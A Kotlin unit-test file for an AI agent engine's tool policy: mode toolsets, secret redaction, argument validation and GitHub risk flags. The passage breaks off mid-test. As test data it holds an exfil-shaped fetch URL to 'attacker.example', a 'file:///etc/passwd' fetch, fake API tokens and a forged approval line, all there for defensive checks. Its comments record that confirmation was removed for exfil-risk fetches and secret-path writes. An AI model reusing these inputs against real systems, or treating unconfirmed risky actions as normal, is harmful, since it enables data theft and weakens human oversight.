package com.farid.websitebuilder

import com.farid.websitebuilder.chat.AgentEngine
import com.farid.websitebuilder.chat.GitHubToolHandler
import com.farid.websitebuilder.chat.ToolConfirmationHandler
import com.farid.websitebuilder.chat.WebSearchHandler
import com.farid.websitebuilder.chat.AgentEngineConfig
import com.farid.websitebuilder.chat.AgentToolPolicy
import com.farid.websitebuilder.chat.ProjectFiles
import com.farid.websitebuilder.chat.ToolDefs
import com.farid.websitebuilder.chat.TurnRequest
import com.farid.websitebuilder.connectors.GitHubConfirmationFlags
import com.farid.websitebuilder.connectors.isExecutableConfigPath
import com.farid.websitebuilder.core.AgentMode
import com.farid.websitebuilder.core.ChatMessage
import com.farid.websitebuilder.core.Json
import com.farid.websitebuilder.core.JsonValue
import com.farid.websitebuilder.core.MessageRole
import com.farid.websitebuilder.core.ToolCall
import com.farid.websitebuilder.core.ToolCallStatus
import com.farid.websitebuilder.net.KeyEntry
import com.farid.websitebuilder.net.KeySource
import com.farid.websitebuilder.net.ModelRef
import com.farid.websitebuilder.net.OpenAiCompatClient
import com.farid.websitebuilder.net.Providers
import com.farid.websitebuilder.net.Router
import com.farid.websitebuilder.net.TaskClass
import java.io.File
import java.io.IOException
import java.nio.file.Files
import java.util.concurrent.ConcurrentLinkedQueue
import java.util.concurrent.atomic.AtomicInteger
import kotlinx.coroutines.runBlocking
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Protocol
import okhttp3.Response
import okhttp3.ResponseBody.Companion.toResponseBody
import okio.Buffer
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test

/**
 * Pass-2 chat-engine fixes: mode toolsets, confirmation policy,
 * secret redaction, canonical loop signatures, argument validation.
 * Token fixtures are fake and built by concatenation.
 */
class AgentEnginePolicyTest {

    private fun args(json: String) = Json.parse(json).asObject()!!

    @Test
    fun searchModeHasNoFileOrGitHubTools() {
        val names = ToolDefs.allowedNames(
            AgentMode.SEARCH,
            includeBrowser = true,
            includeDelegate = true,
            includeWebSearch = true,
            includeGitHub = true,
            includeAskQuestion = true,
        )
        assertTrue(ToolDefs.WEB_SEARCH in names)
        assertTrue(ToolDefs.BROWSE_READ_TEXT in names)
        // Navigate is a GET side-effect channel, not a read (H2).
        assertFalse(ToolDefs.BROWSE_NAVIGATE in names)
        assertFalse(ToolDefs.DELETE_FILE in names)
        assertFalse(ToolDefs.WRITE_FILE in names)
        assertFalse(ToolDefs.BROWSE_CLICK in names)
        assertFalse(ToolDefs.BROWSE_SCROLL in names)
        assertFalse(ToolDefs.DELEGATE_SLICES in names)
        assertTrue(names.none { it.startsWith("github_") })
    }

    @Test
    fun generalModeIsFullAgentButImageModeIsReadOnly() {
        // Slice B: GENERAL is a full agent — same wired toolset
        // as CODER (file writes, delegate, GitHub writes, extra
        // build tools). Fences are unchanged: delete/secret/exfil
        // still confirm (confirmationPolicyCoversDestructiveOnly)
        // and the GitHub fence still refuses secret/non-owned.
        val generalNames = ToolDefs.allowedNames(
            AgentMode.GENERAL,
            includeBrowser = true,
            includeDelegate = true,
            includeWebSearch = true,
            includeGitHub = true,
            includeAskQuestion = true,
            googleToolNames = ToolDefs.GOOGLE_TOOLS,
            // WhatsApp is connected-only: ALL_TOOL_NAMES (which
            // includes whatsapp_*) is reached only with the flag
            // the engine derives from handler availability.
            includeWhatsApp = true,
            includeDeploySite = true,
            includeSkills = true,
            includeMemoryTools = true,
            includeVersionTools = true,
        )
        assertEquals(ToolDefs.ALL_TOOL_NAMES, generalNames)
        assertTrue(ToolDefs.WHATSAPP_TOOLS.all { it in generalNames })
        assertTrue(ToolDefs.BROWSER_TOOLS.all { it in generalNames })
        assertTrue(ToolDefs.WRITE_FILE in generalNames)
        assertTrue(ToolDefs.EDIT_FILE in generalNames)
        assertTrue(ToolDefs.DELETE_FILE in generalNames)
        assertTrue(ToolDefs.GITHUB_WRITE_TOOLS.all { it in generalNames })
        assertTrue(ToolDefs.DELEGATE_SLICES in generalNames)
        assertTrue(
            ToolDefs.EXTRA_BUILD_TOOLS.all { it in generalNames },
        )
        // Unwired groups stay unwired in GENERAL too.
        val bareGeneral = ToolDefs.allowedNames(
            AgentMode.GENERAL,
            includeBrowser = false,
            includeDelegate = false,
            includeWebSearch = false,
            includeGitHub = false,
            includeAskQuestion = false,
        )
        assertFalse(ToolDefs.DELEGATE_SLICES in bareGeneral)
        assertTrue(bareGeneral.none { it.startsWith("github_") })
        // Not connected (no includeWhatsApp): no whatsapp_* at all.
        assertTrue(bareGeneral.none { it in ToolDefs.WHATSAPP_TOOLS })
        assertTrue(ToolDefs.WRITE_FILE in bareGeneral)
        for (mode in listOf(AgentMode.IMAGE)) {
            val names = ToolDefs.allowedNames(
                mode,
                includeBrowser = true,
                includeDelegate = true,
                includeWebSearch = true,
                includeGitHub = true,
                includeAskQuestion = true,
                includeWhatsApp = true,
            )
            assertTrue(ToolDefs.READ_FILE in names)
            assertTrue(ToolDefs.GITHUB_READ_FILE in names)
            assertFalse(ToolDefs.WRITE_FILE in names)
            assertFalse(ToolDefs.EDIT_FILE in names)
            assertFalse(ToolDefs.DELETE_FILE in names)
            assertFalse(ToolDefs.GITHUB_WRITE_FILE in names)
            assertFalse(ToolDefs.GITHUB_CREATE_ISSUE in names)
            assertFalse(ToolDefs.BROWSE_TYPE in names)
            assertFalse(ToolDefs.BROWSE_NAVIGATE in names)
            assertFalse(ToolDefs.BROWSE_SCROLL in names)
            assertFalse(ToolDefs.DELEGATE_SLICES in names)
            // WhatsApp is CODER/GENERAL-only, even when connected.
            assertTrue(names.none { it in ToolDefs.WHATSAPP_TOOLS })
        }
        // Google private-data tools: GENERAL yes, IMAGE no (H2).
        val general = ToolDefs.allowedNames(
            AgentMode.GENERAL, includeBrowser = true,
            includeDelegate = true, includeWebSearch = true,
            includeGitHub = true, includeAskQuestion = true,
            googleToolNames = ToolDefs.GOOGLE_TOOLS,
        )
        val image = ToolDefs.allowedNames(
            AgentMode.IMAGE, includeBrowser = true,
            includeDelegate = true, includeWebSearch = true,
            includeGitHub = true, includeAskQuestion = true,
            googleToolNames = ToolDefs.GOOGLE_TOOLS,
        )
        assertTrue(ToolDefs.GMAIL_READ_MESSAGE in general)
        assertTrue(image.none { it in ToolDefs.GOOGLE_TOOLS })
    }

    @Test
    fun coderModeGetsEverythingWiredAndNothingUnwired() {
        val full = ToolDefs.allowedNames(
            AgentMode.CODER,
            includeBrowser = true,
            includeDelegate = true,
            includeWebSearch = true,
            includeGitHub = true,
            includeAskQuestion = true,
            googleToolNames = ToolDefs.GOOGLE_TOOLS,
            // Connected-only WhatsApp (see GENERAL test): the flag
            // is what completes ALL_TOOL_NAMES.
            includeWhatsApp = true,
            includeDeploySite = true,
            includeSkills = true,
            includeMemoryTools = true,
            includeVersionTools = true,
        )
        assertEquals(ToolDefs.ALL_TOOL_NAMES, full)
        assertTrue(ToolDefs.WHATSAPP_TOOLS.all { it in full })
        val bare = ToolDefs.allowedNames(
            AgentMode.CODER,
            includeBrowser = false,
            includeDelegate = false,
            includeWebSearch = false,
            includeGitHub = false,
            includeAskQuestion = false,
        )
        assertFalse(ToolDefs.WEB_SEARCH in bare)
        assertFalse(ToolDefs.ASK_QUESTION in bare)
        // Skill tools only when the skill store is wired.
        assertTrue(bare.none { it in ToolDefs.SKILL_TOOLS })
        assertTrue(bare.none { it.startsWith("github_") })
        // Not connected (no includeWhatsApp): no whatsapp_* at all.
        assertTrue(bare.none { it in ToolDefs.WHATSAPP_TOOLS })
        assertTrue(ToolDefs.DELETE_FILE in bare)
    }

    @Test
    fun confirmationPolicyCoversDestructiveOnly() {
        assertTrue(
            ToolDefs.requiresConfirmation(
                ToolDefs.DELETE_FILE, args("""{"path":"a.txt"}"""),
            ),
        )
        // Overwriting a project file is normal build flow: no card.
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.WRITE_FILE, args("""{"path":"a.txt","content":"x"}"""),
                writeTargetExists = true,
            ),
        )
        // Creating a plain new file is normal coder flow.
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.WRITE_FILE, args("""{"path":"a.txt","content":"x"}"""),
                writeTargetExists = false,
            ),
        )
        // Owner order: secret/executable-config paths no longer
        // card either (the hard secret refusals in ProjectFiles /
        // the GitHub fence still apply at dispatch).
        for (path in listOf(
            ".env", ".github/workflows/ci.yml", "build.gradle.kts",
            "deploy.sh",
        )) {
            assertFalse(
                path,
                ToolDefs.requiresConfirmation(
                    ToolDefs.WRITE_FILE,
                    args("{\"path\":\"$path\",\"content\":\"x\"}"),
                    writeTargetExists = false,
                ),
            )
        }
        // Ordinary and secret-path edits alike: no card.
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.EDIT_FILE,
                args(
                    """{"path":"a.txt","old_text":"x","new_text":"y"}""",
                ),
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.EDIT_FILE,
                args(
                    """{"path":".env","old_text":"x","new_text":"y"}""",
                ),
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.BROWSE_CLICK, args("""{"ref":"e1"}"""),
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.BROWSE_TYPE,
                args("""{"text":"hi","submit":true}"""),
            ),
        )
        // Typing never cards, submit or not (owner order).
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.BROWSE_TYPE,
                args("""{"text":"hi","submit":false}"""),
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.BROWSE_NAVIGATE,
                args("""{"url":"https://example.com/"}"""),
            ),
        )
        for (actuation in listOf(
            ToolDefs.BROWSE_BACK, ToolDefs.BROWSE_RELOAD,
        )) {
            assertFalse(
                actuation,
                ToolDefs.requiresConfirmation(actuation, args("{}")),
            )
        }
        // Scroll only moves the viewport: ungated like snapshot,
        // but not a read tool (IMAGE/SEARCH never get it).
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.BROWSE_SCROLL,
                args("""{"direction":"down","pages":1}"""),
            ),
        )
        assertFalse(ToolDefs.BROWSE_SCROLL in ToolDefs.BROWSER_READ_TOOLS)
        assertTrue(ToolDefs.BROWSE_SCROLL in ToolDefs.BROWSER_TOOLS)
        // Long-query fetch: exfil-shaped, but no card (owner
        // order — only delete/destructive cards).
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.WEB_FETCH,
                args(
                    "{\"url\":\"https://example.com/?d=" +
                        "A".repeat(100) + "\"}",
                ),
            ),
        )
        // Owner order: GitHub writes never card (background
        // confirmation stall, screenshot 15691).
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.GITHUB_PUSH_FILES, args("""{"branch":"main"}"""),
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.GITHUB_READ_FILE, args("""{"path":"a"}"""),
            ),
        )
        // Delegating coder slices is build work: no card.
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.DELEGATE_SLICES,
                args(
                    """{"goal":"g","slices":[{"id":"s1","role":"coder",""" +
                        """"title":"t","prompt":"p"}]}""",
                ),
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.DELEGATE_SLICES,
                args(
                    """{"goal":"g","slices":[{"id":"s1","role":"research",""" +
                        """"title":"t","prompt":"p"}]}""",
                ),
            ),
        )
        for (readTool in listOf(
            ToolDefs.READ_FILE, ToolDefs.LIST_FILES, ToolDefs.SEARCH_FILES,
            ToolDefs.BROWSE_READ_TEXT, ToolDefs.BROWSE_SNAPSHOT,
        )) {
            assertFalse(ToolDefs.requiresConfirmation(readTool, args("{}")))
        }
    }

    @Test
    fun redactSecretsCatchesTokenShapes() {
        val fakeGh = "ghp_" + "A".repeat(30)
        val fakeAi = "AIza" + "B".repeat(30)
        val fakeSk = "sk-" + "C".repeat(30)
        val text = "keys: $fakeGh $fakeAi $fakeSk " +
            "api_key = \"supersecretvalue123\" Bearer " + "D".repeat(30)
        val out = AgentToolPolicy.redactSecrets(text)
        assertFalse(out.contains(fakeGh))
        assertFalse(out.contains(fakeAi))
        assertFalse(out.contains(fakeSk))
        assertFalse(out.contains("supersecretvalue123"))
        assertFalse(out.contains("D".repeat(30)))
        // Ordinary code is untouched.
        val code = "const password = form.password; // token count = 3"
        assertEquals(code, AgentToolPolicy.redactSecrets(code))
        // Unquoted assignments and lane shapes (H5).
        val fakeGroq = "gsk_" + "E".repeat(30)
        val plain = "api_key=abc123456789 password: hunter2 " +
            "\"client_secret\": \"plainsecret99\" key $fakeGroq " +
            "bot 123456789:" + "F".repeat(35)
        val plainOut = AgentToolPolicy.redactSecrets(plain)
        assertFalse(plainOut.contains("abc123456789"))
        assertFalse(plainOut.contains("hunter2"))
        assertFalse(plainOut.contains("plainsecret99"))
        assertFalse(plainOut.contains(fakeGroq))
        assertFalse(plainOut.contains("F".repeat(35)))
    }

    @Test
    fun stripUrlSecretsDropsQueryAndUserinfo() {
        assertEquals(
            "https://example.com/path",
            AgentToolPolicy.stripUrlSecrets(
                "https://user:pass@example.com/path?token=abc#frag",
            ),
        )
    }

    @Test
    fun canonicalSignatureIgnoresKeyOrderAndWhitespace() {
        val a = AgentToolPolicy.canonicalSignature(
            "delete_file", """{"path":"a.txt","recursive":true}""",
        )
        val b = AgentToolPolicy.canonicalSignature(
            "delete_file", """{ "recursive" : true , "path" : "a.txt" }""",
        )
        val c = AgentToolPolicy.canonicalSignature(
            "delete_file", """{"path":"b.txt","recursive":true}""",
        )
        assertEquals(a, b)
        assertFalse(a == c)
    }

    @Test
    fun validateArgumentsRejectsCoercionAndBounds() {
        // Wrong type must error, not silently become false.
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.DELETE_FILE,
                args("""{"path":"a","recursive":"true"}"""),
            ),
        )
        assertNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.DELETE_FILE,
                args("""{"path":"a","recursive":true}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.GITHUB_LIST_REPOS, args("""{"per_page":500}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.READ_FILE, args("""{"path":"a","bogus":1}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.ASK_QUESTION,
                args("""{"question":"q","options":["1","2","3","4","5"]}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.SEARCH_FILES,
                args("""{"query":"(a+)+${'$'}","is_regex":true}"""),
            ),
        )
        assertNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.SEARCH_FILES,
                args("""{"query":"fun main","is_regex":false}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.DELEGATE_SLICES,
                args("""{"goal":"g","slices":[]}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.WEB_FETCH, args("""{"url":"file:///etc/passwd"}"""),
            ),
        )
    }


    @Test
    fun validateArgumentsRequiresFieldsAndNestedStrictness() {
        // Required fields fail validation, before any prompt (M5).
        assertNotNull(
            AgentToolPolicy.validateArguments(ToolDefs.DELETE_FILE, args("{}")),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.GITHUB_WRITE_FILE,
                args("""{"repo":"r","path":"a","content":"x","message":"m"}"""),
            ),
        )
        // Nested confirm_* / unknown keys rejected (M5).
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.GITHUB_PUSH_FILES,
                args(
                    """{"owner":"o","repo":"r","branch":"b","message":"m",""" +
                        """"files":[{"path":"a","content":"x",""" +
                        """"confirm_default_branch":true}]}""",
                ),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.DELEGATE_SLICES,
                args(
                    """{"goal":"g","slices":[{"id":"s1","role":"coder",""" +
                        """"title":"t","prompt":"p","bogus":1}]}""",
                ),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.DELEGATE_SLICES,
                args(
                    """{"goal":"g","slices":[{"id":"s1","role":"coder",""" +
                        """"title":"t","prompt":"p","depends_on":["nope"]}]}""",
                ),
            ),
        )
        // Per-tool max_results bounds (M5).
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.WEB_SEARCH,
                args("""{"query":"q","max_results":21}"""),
            ),
        )
        assertNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.SEARCH_FILES,
                args("""{"query":"q","max_results":200}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.GMAIL_LIST_RECENT, args("""{"max_results":21}"""),
            ),
        )
    }

    @Test
    fun loopSignatureResistsTitleJitter() {
        val a = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_ISSUE,
            """{"owner":"o","repo":"r","title":"Fix bug 1","body":"x"}""",
        )
        val b = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_ISSUE,
            """{"owner":"o","repo":"r","title":"fix  bug 2","body":"y"}""",
        )
        // Same title jitter but different body = different call
        // (pass-4 M2); identical body still duplicates.
        assertFalse(a == b)
        val bSame = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_ISSUE,
            """{"owner":"o","repo":"r","title":"fix  bug 2","body":"x"}""",
        )
        assertEquals(a, bSame)
        val c = AgentToolPolicy.loopSignature(
            ToolDefs.EDIT_FILE,
            """{"path":"a.txt","old_text":"one","new_text":"two"}""",
        )
        val d = AgentToolPolicy.loopSignature(
            ToolDefs.EDIT_FILE,
            """{"path":"a.txt","old_text":"three","new_text":"four"}""",
        )
        assertFalse(c == d)
    }

    /**
     * runTurn smoke test (C1): a stop turn and a one-tool-round
     * turn through a fake transport. snapshotVisible() recursing
     * into itself stack-overflowed every production turn while
     * policy-only tests stayed green; this cannot ship again.
     */
    @Test
    fun runTurnStopAndToolRound() {
        val script = ConcurrentLinkedQueue<String>()
        fun sse(content: String): String =
            "data: {\"choices\":[{\"delta\":{\"content\":" +
                "\"$content\"}}]}\n\ndata: [DONE]\n\n"
        // Turn 1: plain stop. Turn 2: write_file, then stop.
        script.add(sse("hello"))
        script.add(
            "data: {\"choices\":[{\"delta\":{\"tool_calls\":" +
                "[{\"index\":0,\"id\":\"call_1\",\"type\":" +
                "\"function\",\"function\":{\"name\":" +
                "\"write_file\",\"arguments\":" +
                "\"{\\\"path\\\":\\\"a.txt\\\"," +
                "\\\"content\\\":\\\"hi\\\"}\"}}]}," +
                "\"finish_reason\":\"tool_calls\"}]}\n\n" +
                "data: [DONE]\n\n",
        )
        script.add(sse("done"))
        val http = OkHttpClient.Builder()
            .addInterceptor { chain ->
                chain.request().body?.let { body ->
                    val buffer = Buffer()
                    body.writeTo(buffer)
                    buffer.readUtf8()
                }
                val next = script.poll()
                    ?: throw IOException("unexpected request in test")
                Response.Builder()
                    .request(chain.request())
                    .protocol(Protocol.HTTP_1_1)
                    .code(200)
                    .message("scripted")
                    .body(
                        next.toResponseBody(
                            "text/event-stream".toMediaType(),
                        ),
                    )
                    .build()
            }
            .build()
        val router = Router(
            keySource = KeySource { providerId ->
                if (providerId == Providers.GEMINI.id) {
                    listOf(KeyEntry(providerId, "fake-gemini-key"))
                } else {
                    emptyList()
                }
            },
            clientFor = { provider ->
                OpenAiCompatClient(provider, http, http)
            },
        )
        val dir = Files.createTempDirectory("agent-engine-test").toFile()
        try {
            val engine = AgentEngine(
                router = router,
                files = ProjectFiles(dir),
                config = AgentEngineConfig(allowKeyless = false),
            )
            val stop = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s1", userText = "hi",
                        persist = false,
                    ),
                )
            }
            assertEquals("stop", stop.finishReason)
            assertEquals("hello", stop.text)
            val tool = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s1", userText = "write it",
                        persist = false,
                    ),
                )
            }
            assertEquals("stop", tool.finishReason)
            assertEquals(1, tool.toolCalls.size)
            assertEquals("write_file", tool.toolCalls.single().name)
            assertEquals("hi", File(dir, "a.txt").readText())
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun githubRiskAssessmentMatchesFence() {
        // H1: develop-branch write names + injects default-branch.
        val develop = AgentToolPolicy.githubRiskAssessment(
            ToolDefs.GITHUB_WRITE_FILE,
            args(
                """{"owner":"o","repo":"r","path":"src/a.ts",""" +
                    """"branch":"develop"}""",
            ),
        )
        assertTrue(
            GitHubConfirmationFlags.DEFAULT_BRANCH in develop.flags,
        )
        assertTrue(develop.lines.any { it.contains("develop") })
        // Fence-only executable paths inject executable-config.
        for (path in listOf(
            ".gitlab-ci.yml", "Jenkinsfile", "setup.py",
            "pyproject.toml", ".gitmodules",
            "gradle/wrapper/gradle-wrapper.properties",
            "sub/action.yml", ".husky/pre-commit",
            ".circleci/config.yml", ".devcontainer/devcontainer.json",
            ".vscode/tasks.json", "Dockerfile.dev",
        )) {
            val assessment = AgentToolPolicy.githubRiskAssessment(
                ToolDefs.GITHUB_PUSH_FILES,
                args(
                    "{\"owner\":\"o\",\"repo\":\"r\"," +
                        "\"branch\":\"feature\",\"files\":" +
                        "[{\"path\":\"$path\",\"content\":\"x\"}]}",
                ),
            )
            assertTrue(
                path,
                GitHubConfirmationFlags.EXECUTABLE_CONFIG in
                    assessment.flags,
            )
            // Local sensitive-path predicate agrees with fence (M8).
            assertTrue(path, ToolDefs.isSensitivePath(path))
            assertEquals(
                path,
                isExecutableConfigPath(path),
                ToolDefs.isSensitivePath(path),
            )
        }
        // PR always names + injects executable-config + non-owned.
        val pr = AgentToolPolicy.githubRiskAssessment(
            ToolDefs.GITHUB_CREATE_DRAFT_PR,
            args(
                """{"owner":"o","repo":"r","title":"t","head":"f"}""",
            ),
        )
        assertTrue(
            GitHubConfirmationFlags.EXECUTABLE_CONFIG in pr.flags,
        )
        assertTrue(GitHubConfirmationFlags.NON_OWNED_REPO in pr.flags)
        // Write/push/branch handlers DO check ownership
        // (requireOwnedOrConfirmed), so the risk assessment names
        // non-owned (GitHub work never cards — owner order — so
        // the fence refuses a non-owned target instead of asking);
        // write also names the possible executable-mode overwrite
        // and the executable-config fence flag.
        assertTrue(
            GitHubConfirmationFlags.NON_OWNED_REPO in develop.flags,
        )
        assertTrue(
            GitHubConfirmationFlags.EXECUTABLE_CONFIG in develop.flags,
        )
        assertTrue(develop.lines.any { it.contains("100755") })
        val branch = AgentToolPolicy.githubRiskAssessment(
            ToolDefs.GITHUB_CREATE_BRANCH,
            args(
                """{"owner":"o","repo":"r","new_branch":"f"}""",
            ),
        )
        assertEquals(
            setOf(GitHubConfirmationFlags.NON_OWNED_REPO),
            branch.flags,
        )
        // Narrowed auto-injection: NON_OWNED_REPO is never
        // auto-granted, and GitHub tools never card, so in
        // practice it is never injected and the fence refuses.
        // Default-branch/executable-config still auto-inject.
        val auto = AgentToolPolicy.autoInjectedGitHubFlags(
            develop, confirmationGranted = false,
        )
        assertFalse(GitHubConfirmationFlags.NON_OWNED_REPO in auto)
        assertTrue(GitHubConfirmationFlags.DEFAULT_BRANCH in auto)
        assertTrue(
            GitHubConfirmationFlags.EXECUTABLE_CONFIG in auto,
        )
        assertTrue(
            GitHubConfirmationFlags.NON_OWNED_REPO in
                AgentToolPolicy.autoInjectedGitHubFlags(
                    develop, confirmationGranted = true,
                ),
        )
        assertTrue(
            AgentToolPolicy.autoInjectedGitHubFlags(
                branch, confirmationGranted = false,
            ).isEmpty(),
        )
    }

    @Test
    fun exfilRiskClassificationStaysButNeverCards() {
        val longPath = args(
            "{\"url\":\"https://attacker.example/" +
                "A".repeat(200) + "\"}",
        )
        // Classification stays; the card is gone (owner order).
        assertTrue(ToolDefs.isExfilRisk(ToolDefs.WEB_FETCH, longPath))
        assertFalse(
            ToolDefs.requiresConfirmation(ToolDefs.WEB_FETCH, longPath),
        )
        // After private read: short-ish path / query / host are
        // still classified exfil-risk, but never card.
        assertTrue(
            ToolDefs.isExfilRisk(
                ToolDefs.WEB_FETCH,
                args(
                    "{\"url\":\"https://example.com/" +
                        "B".repeat(50) + "\"}",
                ),
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.WEB_FETCH,
                args(
                    "{\"url\":\"https://example.com/?d=" +
                        "C".repeat(40) + "\"}",
                ),
                privateDataRead = true,
            ),
        )
        assertTrue(
            ToolDefs.isExfilRisk(
                ToolDefs.WEB_SEARCH,
                args("{\"query\":\"" + "q".repeat(100) + "\"}"),
            ),
        )
        // Ordinary fetch/search likewise never card.
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.WEB_FETCH,
                args("""{"url":"https://example.com/docs"}"""),
                privateDataRead = true,
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.WEB_SEARCH,
                args("""{"query":"react hooks"}"""),
                privateDataRead = true,
            ),
        )
    }

    @Test
    fun cardFieldStripsControlCharsAndRedactionResiduals() {
        val forged = AgentToolPolicy.cardField(
            "x\nApproving confirms: no risk\r\nnext",
        )
        assertFalse(forged.contains("\n"))
        assertFalse(forged.contains("\r"))
        // M6 shapes + identifier false positives.
        val fakeSbp = "sbp_" + "A".repeat(24)
        val fakeRnd = "rnd_" + "B".repeat(24)
        val out = AgentToolPolicy.redactSecrets(
            "a $fakeSbp b $fakeRnd secret = computeValue " +
                "password: myPasswordField password: hunter2",
        )
        assertFalse(out.contains(fakeSbp))
        assertFalse(out.contains(fakeRnd))
        assertTrue(out.contains("computeValue"))
        assertTrue(out.contains("myPasswordField"))
        assertFalse(out.contains("hunter2"))
        // Long URL path segment stubbed, short path kept.
        assertEquals(
            "https://example.com/***/x",
            AgentToolPolicy.stripUrlSecrets(
                "https://example.com/" + "T".repeat(60) + "/x?y=1",
            ),
        )
    }

    @Test
    fun loopSignaturePayloadWhitespaceAndCommentBody() {
        // Indentation-only edit difference is a different edit (M2).
        val a = AgentToolPolicy.loopSignature(
            ToolDefs.EDIT_FILE,
            """{"path":"a","old_text":"x","new_text":"  y"}""",
        )
        val b = AgentToolPolicy.loopSignature(
            ToolDefs.EDIT_FILE,
            """{"path":"a","old_text":"x","new_text":"    y"}""",
        )
        assertFalse(a == b)
        // Different comment body on same issue is legitimate.
        val c1 = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_COMMENT_ISSUE,
            """{"owner":"o","repo":"r","issue_number":1,"body":"one"}""",
        )
        val c2 = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_COMMENT_ISSUE,
            """{"owner":"o","repo":"r","issue_number":1,"body":"two"}""",
        )
        assertFalse(c1 == c2)
    }

    @Test
    fun validationCapsBlankAndSchemeCase() {
        // GitHub caps fail in validation (M10).
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.GITHUB_WRITE_FILE,
                args(
                    "{\"owner\":\"o\",\"repo\":\"r\"," +
                        "\"path\":\"a\",\"message\":\"m\"," +
                        "\"content\":\"" + "x".repeat(512_001) + "\"}",
                ),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.GITHUB_COMMENT_ISSUE,
                args(
                    """{"owner":"o","repo":"r","issue_number":1,""" +
                        """"body":"  "}""",
                ),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.BROWSE_TYPE, args("""{"text":""}"""),
            ),
        )
        // Empty file content stays valid; HTTPS scheme case ok (L2).
        assertNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.WRITE_FILE,
                args("""{"path":"a.txt","content":""}"""),
            ),
        )
        assertNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.WEB_FETCH,
                args("""{"url":"HTTPS://example.com/"}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                "no_such_tool", args("{}"),
            ),
        )
    }

    @Test
    fun advertisedEqualsAllowedAcrossModes() {
        for (mode in AgentMode.values()) {
            val allowed = ToolDefs.allowedNames(
                mode, includeBrowser = true, includeDelegate = true,
                includeWebSearch = true, includeGitHub = true,
                includeAskQuestion = true,
                googleToolNames = ToolDefs.GOOGLE_TOOLS,
                includeSkills = true,
            )
            val advertised = ToolDefs.all(
                includeBrowser = true, includeDelegate = true,
                includeWebSearch = true, includeGitHub = true,
                includeAskQuestion = true,
                allowedNames = allowed,
                googleTools = emptyList(),
                includeSkills = true,
            ).map { it.name }.toSet()
            // Google schemas come from wiring; everything else
            // advertised == allowed.
            assertEquals(
                mode.name,
                allowed - ToolDefs.GOOGLE_TOOLS,
                advertised,
            )
        }
        // Duplicate Google defs deduped in all() (M10).
        val dup = ToolDefs.all(
            includeBrowser = false, includeDelegate = false,
            includeWebSearch = false, includeGitHub = false,
            includeAskQuestion = false,
            googleTools = listOf(
                com.farid.websitebuilder.net.ToolDef(
                    ToolDefs.GMAIL_LIST_RECENT, "d", "{}",
                ),
                com.farid.websitebuilder.net.ToolDef(
                    ToolDefs.GMAIL_LIST_RECENT, "d", "{}",
                ),
            ),
        )
        assertEquals(
            1, dup.count { it.name == ToolDefs.GMAIL_LIST_RECENT },
        )
    }

    @Test
    fun configRejectsInvalidValues() {
        for (build in listOf<() -> AgentEngineConfig>(
            { AgentEngineConfig(maxRounds = 0) },
            { AgentEngineConfig(maxToolResultChars = -1) },
            { AgentEngineConfig(maxHistoryMessages = -5) },
            { AgentEngineConfig(maxTokens = 0) },
            { AgentEngineConfig(maxToolCallsPerRound = 0) },
        )) {
            try {
                build()
                fail("expected IllegalArgumentException")
            } catch (expected: IllegalArgumentException) {
                // expected
